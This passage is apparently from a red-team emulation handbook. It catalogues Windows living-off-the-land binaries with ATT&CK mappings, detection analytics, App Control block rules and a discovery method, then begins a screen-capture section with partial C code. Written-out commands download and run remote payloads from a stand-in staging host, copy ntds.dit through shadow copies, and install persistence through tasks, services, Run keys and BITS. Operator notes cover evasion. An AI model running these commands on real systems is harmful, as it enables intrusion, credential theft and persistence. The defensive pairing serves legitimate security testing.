operator-supplied tooling. They are the first reach after a foothold,
because the transfer rides a Microsoft-signed process.

| Binary | Documented abuse pattern | ATT&CK | Notes |
|---|---|---|---|
| certutil.exe | Download a file over HTTP(S) via the URL cache; also base64 encode/decode staging files | T1105, T1140, T1027.013 | Leaves the file in the CryptnetUrlCache when no output path is given; user agents `Microsoft-CryptoAPI/10.0` and `CertUtil URL Agent` are documented IOCs |
| bitsadmin.exe | Create a BITS job that downloads a file in the background via the BITS service | T1105 | Transfers survive reboot and run as the service, not the operator's process; see also Family 5 |
| msedge.exe | Browser used as a downloader, interactively or headless | T1105, T1218.015 | Headless `--dump-dom` against a page carrying base64 content writes the decoded-page text to stdout for redirection |
| esentutl.exe | Copy files — including locked files via VSS — from local or UNC paths, and into/out of alternate data streams | T1105, T1003.003, T1564.004 | The `/vss` copy of `ntds.dit` is the classic credential-access use; admin required for that path |
| findstr.exe | "Download" by reading a file from a WebDAV/SMB path and redirecting every non-matching line to a local file; also writes payloads into ADS | T1105, T1564.004 | The search string must be one that does not occur in the file, so `/V` inverts the match and emits the whole file |
| expand.exe | Copy/expand from a UNC path to a local destination, including into an ADS | T1105, T1564.004 | Primarily a CAB expansion tool; the copy behaviour is the documented abuse |

Verified invocations (LOLBAS):

```
:: certutil — download to an explicit path; -split forces chunked retrieval
certutil.exe -urlcache -split -f https://staging.example.org/tool.exe C:\Users\Public\tool.exe

:: certutil — decode a base64-staged file (T1140)
certutil.exe -decode C:\Users\Public\tool.b64 C:\Users\Public\tool.exe

:: bitsadmin — the job is created, populated, resumed, then completed
bitsadmin /create 1
bitsadmin /addfile 1 https://staging.example.org/tool.exe C:\Users\Public\tool.exe
bitsadmin /RESUME 1
bitsadmin /complete 1

:: esentutl — copy a locked file through its shadow copy (admin)
esentutl.exe /y /vss C:\Windows\NTDS\ntds.dit /d C:\Users\Public\ntds.dit

:: findstr — read a remote file and write every line to a local file
findstr /V /L W3AllLov3LolBas \\webdav.example.org\share\tool.exe > C:\Users\Public\tool.exe

:: expand — copy from a UNC path to a local destination
expand \\files.example.org\share\tool.exe C:\Users\Public\tool.exe

:: msedge — headless retrieval of base64 content embedded in a page
msedge.exe --headless --disable-gpu --dump-dom "https://staging.example.org/payload.html" > C:\Users\Public\payload.b64
```

Operator notes for this family:
- certutil downloads are the single most hunted LOLBin behaviour in modern
  telemetry; treat any certutil use as a calibration-grade noise event, not
  a quiet one.
- BITS is the patient option: the service throttles itself, retries, and
  resumes across reboots, which fits long-haul pacing — and BITS job
  creation is itself a logged, hunted event.
- findstr/expand staging only reaches SMB/WebDAV paths; neither speaks
  HTTP to the open internet. Plan the staging host accordingly.

### Family 2 — Script hosts and execution proxies
These binaries exist to run code — script, DLL exports, or COM objects — and
lend that execution their signed identity.

| Binary | Documented abuse pattern | ATT&CK | Notes |
|---|---|---|---|
| mshta.exe | Execute a local or remote .hta; execute inline `javascript:` / `vbscript:` URLs, including `GetObject("script:...")` monikers that pull a remote scriptlet | T1218.005, T1105 | A remote URL argument also downloads the payload into INetCache; child processes of mshta are a primary analytic |
| rundll32.exe | Call an exported function in an arbitrary DLL (`dll,EntryPoint`), load a DLL from an SMB share, run the `javascript:` mshtml proxy, or activate a COM server by CLSID with `-sta` | T1218.011 | The comma syntax with no space is required; network connections from rundll32 are documented IOCs |
| regsvr32.exe | Execute a remote or local .sct scriptlet through scrobj.dll (the "Squiblydoo" pattern); execute code in a DLL's `DllRegisterServer` / `DllUnregisterServer` | T1218.010 | `/s /n /u /i:<url> scrobj.dll` — `/u` selects the unregister path, `/i` passes the scriptlet URL |
| wscript.exe / cscript.exe | Run .js/.vbs/.wsf script files, including scripts stored in alternate data streams via `//e:` engine selection | T1059.005, T1059.007, T1564.004 | wscript is the GUI host (no console), cscript the console host; both are default script associations, so user execution often lands here |
| powershell.exe / pwsh.exe | Full .NET scripting interpreter: in-memory download-and-execute, encoded commands, execution-policy override per process | T1059.001 | Not a LOLBAS "binary" entry in the same sense — it is the interpreter itself; parameters verified against Microsoft's about_PowerShell_exe documentation |
| forfiles.exe | Indirect execution: run a command once per matched file (`/c`), which breaks direct parent-child expectations | T1202 | Requires a match to exist — the documented pattern matches notepad.exe in System32 purely as the trigger |
| pcalua.exe | Program Compatibility Assistant proxy: open an EXE, DLL, or CPL with `-a` so the signed PCA host launches it | T1202 | `-c` supplies the compatibility-mode argument for CPL execution |
| ssh.exe | The inbox OpenSSH client executes local commands through its own options: `ProxyCommand`, `LocalCommand` (with `PermitLocalCommand=yes`), and `KnownHostsCommand` — the last fires during key exchange, before authentication completes; a DLL can also be loaded via the `PKCS11Provider` option | T1202 | Present since Windows 10 1809 / Server 2019; LOLBAS notes the config-file variant (`-F`, `%USERPROFILE%\.ssh\config`) hides the options from the command line entirely, leaving only the ssh → cmd parentage as the analytic |
| Appvlp.exe (Office) | The App-V component shipped with Microsoft Office executes a .bat file — including from a WebDAV path — or launches powershell.exe as its own child process | T1218 | The one Office binary with a full LOLBAS entry (under OtherMSBinaries); it exists only where Office's App-V client components are installed, which is a shrinking population — verify presence in discovery, never assume it |

Verified invocations (LOLBAS; PowerShell parameters per Microsoft Learn):

```
:: mshta — remote HTA, and inline JavaScript pulling a remote scriptlet
mshta.exe https://staging.example.org/payload.hta
mshta.exe javascript:a=GetObject("script:https://staging.example.org/payload.sct").Exec();close();

:: rundll32 — DLL export execution, and the mshtml JavaScript proxy
rundll32.exe C:\Users\Public\payload.dll,EntryPoint
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();GetObject("script:https://staging.example.org/payload.sct")

:: regsvr32 — remote scriptlet through scrobj.dll
regsvr32.exe /s /n /u /i:https://staging.example.org/payload.sct scrobj.dll

:: wscript / cscript — script stored in an alternate data stream
wscript.exe //e:vbscript C:\Users\Public\notes.txt:script.vbs
cscript.exe //e:vbscript C:\Users\Public\notes.txt:script.vbs

:: powershell — per-process policy override and in-memory execution
powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Users\Public\stage.ps1
powershell.exe -NoProfile -EncodedCommand <base64-encoded UTF-16LE command>
powershell.exe -NoProfile -Command "IEX (New-Object Net.WebClient).DownloadString('https://staging.example.org/stage.ps1')"

:: forfiles — indirect command execution on a guaranteed match
forfiles /p C:\Windows\System32 /m notepad.exe /c "C:\Users\Public\payload.exe"

:: pcalua — proxy execution through the Program Compatibility Assistant
pcalua.exe -a C:\Users\Public\payload.exe

:: ssh — local command execution through the OpenSSH client's own options
ssh.exe -o "StrictHostKeyChecking=no" -o "PermitLocalCommand=yes" -o "LocalCommand=C:\Users\Public\payload.exe" user@host
ssh.exe -o ProxyCommand="C:\Users\Public\payload.exe" .
```

Operator notes for this family:
- `-EncodedCommand` requires the command encoded as base64 of UTF-16LE
  bytes; any other encoding fails silently into an error exit. The
  parameter is also one of the most string-matched command lines in
  existence — assume it is read.
- PowerShell's real telemetry is not the process command line: Script Block
  Logging (Event 4104) and AMSI see the de-obfuscated content. Encoded or
  downloaded, the script body is what defenders record.
- The regsvr32 scriptlet pattern depends on scrobj.dll fetching and running
  the remote .sct; it fails where outbound HTTP from system binaries is
  proxied or blocked, which is increasingly the default.

### Family 3 — Installation and registration utilities
Installers and registration tools run code because running code is their
job: custom actions, installer classes, and COM registration all execute
operator-supplied logic inside a trusted Microsoft binary.

| Binary | Documented abuse pattern | ATT&CK | Notes |
|---|---|---|---|
| msiexec.exe | Silently install a crafted MSI, including from a remote URL; apply a remote transform (.mst) carrying the payload to a benign signed MSI; register/unregister a DLL via `/y` and `/z` | T1218.007 | `/q` / `/quiet` suppresses the UI; remote-URL installs make msiexec itself the network process |
| cmstp.exe | Silently install a crafted Connection Manager profile (.inf) whose `UnRegisterOCXSection` runs a scriptlet through scrobj.dll; also a documented UAC-bypass and DLL sideload host | T1218.003 | `/ni /s` = no desktop icon, silent; the INF can be local or a remote URL |
| installutil.exe | Execute a .NET assembly's installer class — the `/U` uninstall path is the documented trigger — with logging suppressed | T1218.004 | `/logfile= /LogToConsole=false` removes the console/log noise the tool normally produces; the assembly's code runs during "uninstall" |
| regasm.exe | Load a .NET assembly and run its `[ComRegisterFunction]` / `[ComUnregisterFunction]` methods during COM registration | T1218.009 | Registration path needs local admin per LOLBAS; the `/U` unregister path runs as user |
| regsvcs.exe | Same registration execution as regasm, through the COM+ services registration tool | T1218.009 | Documented as running as user for the plain registration form |
| odbcconf.exe | Execute a DLL's `DllRegisterServer` via the `REGSVR` action, load a DLL named in a response file (`-f file.rsp`), or install a fake ODBC driver DLL | T1218.008 | The response-file form moves the suspicious string off the command line and into a file |

Verified invocations (LOLBAS):

```
:: msiexec — silent install, local and remote forms
msiexec.exe /quiet /i C:\Users\Public\payload.msi
msiexec.exe /q /i https://staging.example.org/payload.msi
msiexec.exe /y C:\Users\Public\payload.dll

:: cmstp — silent install of a crafted profile
cmstp.exe /ni /s C:\Users\Public\profile.inf

:: installutil — execute a .NET assembly through the uninstall path
InstallUtil.exe /logfile= /LogToConsole=false /U C:\Users\Public\payload.dll

:: regasm / regsvcs — registration-time code execution
regasm.exe /U C:\Users\Public\payload.dll
regsvcs.exe C:\Users\Public\payload.dll

:: odbcconf — register-server action against a DLL
odbcconf.exe /a {REGSVR C:\Users\Public\payload.dll}
```

Dated honesty note — WMIC:
WMIC (`wmic.exe`) belongs in this catalogue historically — `wmic process
call create` for execution (including remotely via `/node:`) and the
`/format:` XSL scriptlet pattern ("Squiblytwo") are documented LOLBAS
entries — but it must not be planned against current Windows. Microsoft's
own timeline: WMIC was deprecated in Windows Server in 2016 and in Windows
10 version 21H1 in 2021; it became an optional Feature on Demand in
Windows 11 22H2 (2022); it was disabled by default in Windows 11 23H2 and
24H2 (2024); it was removed on upgrade to Windows 11 25H2 (2025); and the
August 2026 updates removed it — including the Feature on Demand — from
supported Windows 11 versions entirely. WMI itself is not removed; only
the wmic.exe front end is. The supported replacement is PowerShell's CIM
cmdlets, which is also what an operator falls back to. Any emulation plan
that lists WMIC against a current Windows 11 target is out of date, and
any detection written for wmic.exe alone now guards a shrinking legacy
estate — record both facts in the campaign plan rather than silently
dropping the row.

### Family 4 — Debugging and developer tools abused
Build and diagnostic tooling ships with a compiler's trust and a script
engine's flexibility. These are the highest-capability LOLBins and the
easiest to baseline, because most workstations should never run them.

| Binary | Documented abuse pattern | ATT&CK | Notes |
|---|---|---|---|
| msbuild.exe | Build a project file whose inline task (`UsingTask` with a `CodeTaskFactory` fragment) compiles and runs arbitrary C# at build time; response files (`.rsp`) move options off the command line; a logger DLL is loaded and executed | T1127.001, T1036 | Present wherever the .NET Framework or Visual Studio Build Tools are installed; LOLBAS IOC: "msbuild.exe should not normally be executed on workstations" |
| mofcomp.exe | Compile a MOF file into the WMI repository — the mechanism that installs WMI event subscriptions (see Family 5) and arbitrary WMI classes | T1218 / repository modification | Legitimate use is rare outside SCCM/ConfigMgr-managed estates, which is exactly the baseline question to ask |
| Microsoft.XslDebugger.Host.exe | Visual Studio's XSLT debugger host executes script embedded in an XML/XSL pair when passed `/enable:all` | T1218 (per LOLBAS) | Developer-machine only; documented IOCs include any execution whose parent is not devenv.exe |

Verified invocations (LOLBAS):

```
:: msbuild — build (and thereby execute) a project file with an inline task
msbuild.exe C:\Users\Public\payload.csproj

:: msbuild — options supplied from a response file instead of the command line
msbuild.exe @C:\Users\Public\payload.rsp

:: mofcomp — compile a MOF file into the WMI repository
mofcomp.exe C:\Windows\Temp\payload.mof
```

An msbuild inline task, in the documented shape (the project file is the
payload; the C# inside `Code` is what runs):

```xml
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="Run">
    <ExampleTask />
  </Target>
  <UsingTask TaskName="ExampleTask" TaskFactory="CodeTaskFactory"
             AssemblyFile="C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Build.Tasks.v4.0.dll">
    <Task>
      <Code Type="Class" Language="cs">
        <![CDATA[
          using System;
          using Microsoft.Build.Framework;
          using Microsoft.Build.Utilities;
          public class ExampleTask : Task {
            public override bool Execute() {
              System.Diagnostics.Process.Start("calc.exe");
              return true;
            }
          }
        ]]>
      </Code>
    </Task>
  </UsingTask>
</Project>
```

Operator notes for this family:
- Inline-task msbuild requires the `CodeTaskFactory` path, which modern
  .NET (Core) msbuild does not support the same way; the Framework copy
  under `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\` is the reliable
  host, and its presence is a planning check, not an assumption.
- Developer workstations are the one environment where msbuild execution is
  baseline-normal. The detection hypothesis must therefore key on the
  project file's location and parentage, not on the binary alone.

### Family 5 — Persistence-capable binaries
Any execution LOLBin becomes persistence when a system mechanism re-invokes
it. These are the binaries whose documented purpose is that re-invocation —
or whose artefacts survive reboot by design.

| Binary / mechanism | Persistence pattern | ATT&CK | Artefact defenders enumerate |
|---|---|---|---|
| schtasks.exe | Create a task on a schedule, at logon, or on an event, locally or on a remote host (`/s`) | T1053.005 | Task Scheduler Operational log, Security 4698, the task XML under `C:\Windows\System32\Tasks` |
| sc.exe | Create or reconfigure a service whose `binPath` runs the payload at boot as SYSTEM | T1543.003 | Security 4697, System log 7045, the service registry key |
| bitsadmin.exe | A BITS job with `/SetNotifyCmdLine` runs a command when the transfer completes; the job itself persists in the BITS queue across reboots until completed or cancelled | T1197 | BITS-Client Operational log, job enumeration (`bitsadmin /list /allusers`) |
| reg.exe | Write a Run / RunOnce value that Explorer executes at logon | T1547.001 | Sysmon 13 on the Run keys, autoruns diffing |
| mofcomp.exe + WMI repository | Compile a permanent WMI event subscription (`__EventFilter`, `__EventConsumer`, `__FilterToConsumerBinding`) that fires a consumer on a system event | T1546.003 | WMI-Activity Operational log, repository enumeration, Sysmon and EDR WMI-subscription analytics |

Verified invocations (LOLBAS):

```
:: schtasks — run a command every minute; and daily on a remote host
schtasks /create /sc minute /mo 1 /tn "TaskName" /tr "C:\Users\Public\payload.exe"
schtasks /create /s targethost /tn "TaskName" /tr "C:\Users\Public\payload.exe" /sc daily

:: sc — create an auto-start service (note: the space after binPath= is required syntax)
sc.exe create SvcName binPath= "C:\Users\Public\payload.exe" start= auto
sc.exe start SvcName

:: bitsadmin — download job that executes a command on completion
bitsadmin /create 1
bitsadmin /addfile 1 https://staging.example.org/tool.exe C:\Users\Public\tool.exe
bitsadmin /SetNotifyCmdLine 1 C:\Users\Public\tool.exe NULL
bitsadmin /RESUME 1
bitsadmin /complete 1

:: reg — logon persistence via the Run key
reg.exe add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v Updater /t REG_SZ /d "C:\Users\Public\payload.exe" /f
```

Operator notes for this family:
- Every row here creates a durable, enumerable artefact. That is the point
  of the persistence phase and also its cost: each entry belongs in the
  cleanup register at creation time, with the removal command written next
  to it (`schtasks /delete`, `sc.exe delete`, `bitsadmin /cancel`, `reg
  delete`), per the cleanup discipline earlier in this file.
- BITS persistence is bounded: a job that never completes is eventually
  garbage-collected by the service, and `/SetNotifyCmdLine` fires once per
  job completion — it is a trigger, not a resident implant.

### The Unix counterpart — GTFOBins (brief)
The Unix equivalent catalogue is GTFOBins (gtfobins.github.io), which
LOLBAS itself points to for Unix binaries. Its organising axis is different:
not download/execute functions of signed binaries, but privilege functions —
what a binary can do when reachable through `sudo`, a SUID/SGID bit, or
Linux capabilities, plus shell-escape functions of interactive programs
(pagers, editors, language interpreters). The deep catalogue belongs to the
Linux privilege-escalation material (`privesc-linux` covers the sudo depth);
for this file, the operational point is only the symmetry: on both
platforms, the post-exploitation toolkit is the operating system's own
toolkit, and the defender's problem is baselining legitimate tools, not
hunting foreign binaries.

### Detection pairing — per family
This library pairs offence with detection honestly: a LOLBin technique that
has no stated detection surface has not been planned, only listed.

| Family | Primary telemetry | Command-line / behavioural analytics that actually fire |
|---|---|---|
| Download & staging | Sysmon 1 (process create), 3 (network), 11 (file create), 22 (DNS); proxy logs | certutil with `-urlcache`/`-verifyctl`/`-split` or a URL argument; any LOLBin initiating an internet connection; file creation by a binary whose job is not file creation; known LOLBin user agents at the proxy |
| Script hosts & proxies | Sysmon 1 with full command line, 7 (image load); PowerShell 4104 + AMSI; Sysmon 3 | mshta/rundll32/regsvr32 with a URL or `script:` moniker in the command line; script hosts spawning shells or LOLBins as children; regsvr32 making network connections (it has no legitimate reason to); CLR DLLs loading into hosts that are not .NET applications |
| Installation utilities | Sysmon 1, 11, 12–14 (registry); MSI installer logging; Security 11707/11708 (MSI install success/failure) | msiexec with a URL or TRANSFORMS argument; installutil with `/U` and suppressed logging; cmstp executed at all outside a VPN-profile deployment; odbcconf with REGSVR or `-f` |
| Dev tools abused | Sysmon 1, 3, 7, 11 | msbuild/mofcomp on a workstation at all; msbuild whose project file sits in a user-writable path or whose parent is an Office app, browser, or script host; msbuild making network connections |
| Persistence-capable | Security 4698/4697, Task Scheduler and BITS Operational logs, Sysmon 12–14, WMI-Activity log | Task/service creation by a non-admin tooling context; BITS jobs with a notify command line; Run-key writes by anything other than an installer; new permanent WMI subscriptions — near-zero legitimate base rate outside management tooling |
| All families | Sysmon 1 parentage + hash/signature fields; EDR process tree | The durable analytic is relational, not lexical: a signed binary is suspicious because of its parent, its child, its network peer, or its working directory — rarely because of its name. Command-line string matching alone loses to trivial argument reordering; parent/child and network analytics do not |

Baseline rule for defenders, stated for the report: for each binary above,
the estate either has a measured legitimate-use population (named hosts,
named parents, named hours) or the binary's execution is an alert by
default. "Too noisy to alert on" without that measurement is an unmeasured
claim, and this file does not accept unmeasured claims from either side.

### Application control — WDAC and AppLocker as the control plane
The detection pairing above assumes the binary is allowed to run and asks
whether anyone noticed. Application control asks the prior question:
whether the binary may run at all. It is the one preventive control that
changes the LOLBin problem structurally, because the catalogue's whole
premise — a signed Microsoft binary is present and executable — stops
being a given. Two Microsoft technologies implement it, and they are not
interchangeable:

| Technology | Enforcement model | Rule shape | Standing |
|---|---|---|---|
| WDAC — Windows Defender Application Control, now branded App Control for Business | Code-integrity policy enforced by Windows code integrity, device-wide, applying from boot; policies are XML compiled to a signed or unsigned policy binary. With the UMCI rule option enabled, enforcement extends from kernel drivers to user-mode binaries and scripts | Signer (publisher/certificate), hash, and file-attribute rules in base policies, extended by supplemental policies (multiple-policy format, Windows 10 1903+); explicit deny rules take precedence over allows. Audit mode logs what enforcement would block — CodeIntegrity Operational event 3076 in audit mode, 3077 when enforcing | The control Microsoft services as a security feature and positions as the application-control boundary |
| AppLocker | Per-user and per-group rules evaluated by the Application Identity service | Five rule collections — executable, Windows Installer, script, DLL, and packaged app — each with publisher, path, or file-hash conditions (per Microsoft Learn's AppLocker documentation) | The lighter layer: useful for per-user scoping on shared devices, but Microsoft's servicing posture treats App Control as the security feature and AppLocker as receiving security fixes |

**Microsoft's recommended block rules.** An allow policy that trusts a
broad signer — "anything Microsoft-signed may run" is the common starting
template — allows most of this catalogue by construction, because the
catalogue is Microsoft-signed. Microsoft's own answer is published on
Microsoft Learn under the title "Applications that can bypass App Control
and how to block them": a set of recommended block rules (also surfaced in
tooling as the recommended user-mode block rules), shipped as a policy an
estate can merge into an existing App Control policy or deploy as its own
base policy alongside the others (Windows 10 1903+). Microsoft also ships
example policies under `C:\Windows\schemas\CodeIntegrity\ExamplePolicies`
as starting templates. The block rules are deny rules aimed at
applications Microsoft itself documents as usable to circumvent an allow
policy; the deny rules key on file attributes including the binary's
original file name, so a renamed copy still matches the rule written for
it. At category level, the list names:

| Category on Microsoft's list | Binaries named (examples) | Why they are on it |
|---|---|---|
| Script hosts | mshta.exe, wscript.exe, cscript.exe | General-purpose script execution inside a signed host — Family 2 of this catalogue |
| Build and compiler tools | msbuild.exe, Microsoft.Workflow.Compiler.exe, aspnet_compiler.exe, dotnet.exe, csi.exe, rcsi.exe, fsi.exe, fsianycpu.exe, wfc.exe | Tools whose documented job is compiling and running supplied code — Family 4 |
| Debuggers | cdb.exe, kd.exe, ntsd.exe, windbg.exe | Attach-and-inspect tooling with code-execution primitives, present only where debugging tools are installed |
| Management command line | wmic.exe | Remote process creation and query from a signed shell — see also the dated WMIC note in Family 3 |
| Subsystem launchers | bash.exe, wsl.exe, wslhost.exe | A second operating-system environment reachable from a signed launcher, outside the Windows policy's view of what runs inside it |
| Installer and registration helpers | addinutil.exe, infdefaultinstall.exe, runscripthelper.exe | Installation-time code execution paths of the Family 3 kind |

The overlap with the families above is the point, and it should be stated
that way in a report: Microsoft's block list and the LOLBAS catalogue are
two views of substantially the same population, one written by the vendor
as a deny list and one by the community as a capability catalogue. An
estate that runs App Control without the recommended block rules has, in
effect, allow-listed the overlap.

**The honest limits.** Application control is the strongest preventive
answer in this section, and it still has four structural limits an
assessment must record rather than discover mid-operation:

- **Block rules vs the discovery problem.** The block list is a deny list
  maintained after the fact. The discovery methodology in the next
  subsection exists because new abusable binaries — and new abuse modes of
  already-allowed binaries — appear continuously, and a Microsoft-signed
  binary that is not on the block list passes a signer-trusting policy
  exactly as designed. The list narrows the catalogue; it cannot close
  it, because the catalogue is a property of everything the OS ships, and
  the list is a snapshot of what has been noticed so far.
- **DLL coverage is a policy decision, not a default.** Several catalogue
  families deliver their payload as a DLL loaded by an allowed host
  (rundll32, regsvr32, odbcconf). AppLocker's DLL rule collection is not
  enabled by default — Microsoft Learn's own documentation warns that
  enabling it requires an allow rule for every DLL each allowed
  application loads and that checking every DLL load costs performance.
  Under WDAC, user-mode and script coverage likewise depends on the rule
  options the deployed policy actually enables; a policy that never
  switched that coverage on governs a narrower surface than its author
  may believe. Record which collections and options are enforced, per
  host class, before predicting what a DLL-shaped technique will meet.
- **Script rules govern script files, not script execution.** AppLocker's
  script collection covers script files by extension (.ps1, .bat, .cmd,
  .vbs, .js, per Microsoft Learn) — it says nothing about code an allowed
  interpreter is handed interactively or in memory. Under App Control,
  Microsoft documents that interactive PowerShell sessions fall back to
  Constrained Language Mode when the policy does not trust the code —
  a real constraint, and a different one from "scripts are blocked":
  the interpreter still runs, with its full-language surface removed.
  Plans and findings must name which of those two states a host is in.
- **Managed installer is trust by origin, not by content.** Both WDAC's
  managed-installer option and the Intelligent Security Graph trade
  explicit rules for provenance: files a designated installer wrote are
  trusted because of who wrote them. Microsoft is explicit that these
  heuristics do not carry the guarantees of signer or hash rules.
  Operationally: software installed before the managed installer was
  designated is not tagged retroactively and needs explicit rules; and
  anything the managed installer itself can be induced to install
  inherits the trust the policy granted the installer. An estate's real
  policy is therefore partly the installer's behaviour, and an assessment
  that reads only the policy XML has read only part of it.

**How operator LOLBin choices change when application control is
present.** This is an assessment-planning shift, not a technique change:

- The first discovery question changes. Before "which LOLBins exist on
  this host", the plan asks "what does the applied policy allow, audit,
  or deny on this host class" — answerable from the CodeIntegrity logs
  and the policy artefacts already on the box, and recorded per host
  class exactly like the presence checks in the families above.
- Choices narrow to in-policy binaries. A technique that needs a binary
  on the recommended block list is no longer a quiet option that happens
  to be signed; on an enforcing host it is a policy violation that the
  platform itself logs (3077), which makes it a calibration-grade noise
  event by construction — the same status this file already assigns to
  certutil downloads, arrived at from the other direction.
- Command-line analytics become the main detection surface, and plans
  should assume it. When the binary set is constrained to what policy
  allows, the defender's remaining signal is what the allowed binary was
  asked to do — the parentage, argument, and network analytics in the
  detection-pairing table above. An emulation plan under application
  control is therefore planned against those analytics first, not
  against a binary allow/deny question that policy has already answered.
- Host class decides the fight. Microsoft's own guidance allows the
  block-listed tools where a scenario genuinely needs them — its note
  that msbuild.exe should be allowed where it is used to build managed
  applications and blocked elsewhere is the standing example. Developer
  workstations and build servers will therefore carry a materially wider
  in-policy catalogue than standard workstations, and the assessment
  records that difference as a finding about policy scoping, not as an
  operator discovery.
- The reportable finding changes shape. Under application control the
  honest finding is "policy P, as deployed on host class H, permits
  binary B to perform action A" — evidenced by the policy and the audit
  log — rather than "binary B executed and was not detected". The first
  form names the control change that closes it; the second only names a
  monitoring gap.

### LOLBin discovery methodology — finding new ones
New LOLBins are found by method, not by luck. The methodology below is how
the LOLBAS catalogue itself grows; it is also how an operator checks whether
an estate-specific binary (a vendor tool, an in-house updater) is a LOLBin
nobody has catalogued yet.

1. **Inventory the signed surface.** Enumerate executables in System32,
   SysWOW64, Program Files, and the .NET Framework directories; record
   signer, original filename, and whether the binary is present by default
   or only with a feature/role. LOLBAS's own acceptance criteria start
   here: the binary must be a genuine OS or Microsoft component, not
   something the operator brought.
2. **Score capabilities, not names.** For each candidate, test against a
   capability matrix: can it (a) fetch a remote file, (b) execute code from
   a file it did not ship with, (c) load an arbitrary DLL or assembly,
   (d) accept a URL, UNC path, or ADS as an argument, (e) run a script
   language, (f) install/register something, (g) be re-invoked by the
   system after reboot? Any single "yes" is a candidate entry; two or more
   compose into chains.
3. **Read the help and the imports.** `/?`, `-help`, and the vendor's own
   documentation first; then the binary's import table and strings for
   URL handling, `LoadLibrary`-family calls, COM registration exports, and
   script-engine references. Most LOLBin behaviours are documented features
   read adversarially, not bugs.
4. **Check the neighbours.** A binary that is not itself abusable often has
   a sibling that is: the same product's installer, its COM server, its
   scripting host, its file-format handler. Catalogues grow sideways.
5. **Verify in the lab, then write the detection with the entry.** A
   candidate is not a LOLBin until the behaviour is reproduced on a clean
   build and the telemetry it produces is recorded. An entry without its
   detection pairing repeats the mistake this file exists to prevent.
6. **Submit upstream.** LOLBAS (Windows), GTFOBins (Unix), and HijackLibs
   (DLL search-order) are the standing public catalogues; a verified new
   entry contributed there improves every later operation's planning —
   including the defenders'.


## Deep dive — Screen capture as an operator technique (ATT&CK T1113)
Screen capture is MITRE ATT&CK T1113, "Screen Capture", in the Collection
tactic (TA0009) — verified against attack.mitre.org for this section; the
technique has no sub-techniques and covers Linux, Windows, and macOS.
ATT&CK's own description names the same three native routes this deep dive
is built on: the .NET `Graphics.CopyFromScreen` method on Windows, `xwd`
on Linux, and `screencapture` on macOS. It is one of the oldest collection
techniques in the catalogue and one of the most honestly bounded: what can
be captured is decided entirely by the session, the display server, and the
platform's privacy permissions — not by operator skill. Those bounds are
stated per platform below, because an emulation plan that promises captures
the platform will not produce is a fabricated capability.

Why operators task it at all: a screenshot proves what a user was actually
looking at — the open document, the internal application's real UI, the
data a workflow touches — in a form a sponsor understands instantly. It is
also evidence-grade collection with a data-handling cost: captures routinely
contain personal and regulated content that was never in scope to collect,
which is why the scope record's data rules (what may be viewed, copied, or
must never be touched) apply to every frame before the first one is taken.

### Windows — capture APIs and the session problem
| API / route | What it captures | Requirements and honest limits |
|---|---|---|
| GDI: `BitBlt` from the screen DC into a compatible bitmap, pixels extracted with `GetDIBits` | The visible desktop of the caller's window station / desktop | The workhorse route (full code below). Captures only what the caller's session and desktop show; hardware-accelerated and protected content may come back black |
| .NET `Graphics.CopyFromScreen` | Same GDI path, managed wrapper | The route ATT&CK names; identical session limits |
| DXGI Desktop Duplication (`IDXGIOutput1::DuplicateOutput`, then `IDXGIOutputDuplication::AcquireNextFrame`) | A stream of desktop frames as GPU textures, per output | The modern high-performance route used by remote-desktop and streaming software; still bound to the caller's session, and the application must handle desktop switches (UAC secure desktop transitions surface as access-lost and force re-duplication) |
| `PrintWindow` with `PW_RENDERFULLCONTENT` (0x00000002) | One window's content, rendered by the window's own process — including windows that are occluded or composed by DWM in ways a screen-region `BitBlt` gets wrong | Per-window, so it answers "what is in this application" rather than "what is on screen"; without the flag, some windows return blank or stale content |
| Simulated Print Screen key / clipboard read | Whatever the shell places on the clipboard | Documented in ATT&CK procedure examples for real malware; fragile, user-visible, and races the user's own clipboard use |

Complete GDI capture pattern — this is the whole program, not a fragment.
It captures the primary display to a 24-bit BMP:

```c
/* capture.c — full-screen GDI capture to capture.bmp
 * Build (MSVC):  cl capture.c /link user32.lib gdi32.lib
 * Build (MinGW): gcc capture.c -o capture.exe -luser32 -lgdi32
 */
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>

int main(void)
{
    int width  = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);
    if (width == 0 || height == 0)
        return 1;

    HDC hScreenDC = GetDC(NULL);
    if (!hScreenDC)
        return 1;
    HDC hMemoryDC = CreateCompatibleDC(hScreenDC);
    HBITMAP hBitmap = CreateCompatibleBitmap(hScreenDC, width, height);
    if (!hMemoryDC || !hBitmap) {
        if (hBitmap)   DeleteObject(hBitmap);
        if (hMemoryDC) DeleteDC(hMemoryDC);
        ReleaseDC(NULL, hScreenDC);
        return 1;
    }
    HGDIOBJ hOld = SelectObject(hMemoryDC, hBitmap);

    if (!BitBlt(hMemoryDC, 0, 0, width, height,
                hScreenDC, 0, 0, SRCCOPY | CAPTUREBLT)) {
        SelectObject(hMemoryDC, hOld);
        DeleteObject(hBitmap);
        DeleteDC(hMemoryDC);
        ReleaseDC(NULL, hScreenDC);
        return 2;
    }

    BITMAPINFOHEADER bi;
    ZeroMemory(&bi, sizeof(bi));
    bi.biSize        = sizeof(BITMAPINFOHEADER);
    bi.biWidth       = width;
    bi.biHeight      = -height;   /* negative height = top-down rows */
    bi.biPlanes      = 1;
    bi.biBitCount    = 24;
    bi.biCompression = BI_RGB;

    DWORD stride    = (DWORD)((width * 3 + 3) & ~3);
    DWORD imageSize = stride * (DWORD)height;
    BYTE *pixels = (BYTE *)malloc(imageSize);
    if (!pixels) {
        SelectObject(hMemoryDC, hOld);
        DeleteObject(hBitmap);
        DeleteDC(hMemoryDC);
        ReleaseDC(NULL, hScreenDC);
        return 3;
    }

    int lines = GetDIBits(hMemoryDC, hBitmap, 0, (UINT)height, pixels,
                          (BITMAPINFO *)&bi, DIB_RGB_COLORS);

    SelectObject(hMemoryDC, hOld);
    DeleteObject(hBitmap);
    DeleteDC(hMemoryDC);
    ReleaseDC(NULL, hScreenDC);

    if (lines == 0) {
        free(pixels);
        return 4;
    }

    BITMAPFILEHEADER bf;
    ZeroMemory(&bf, sizeof(bf));
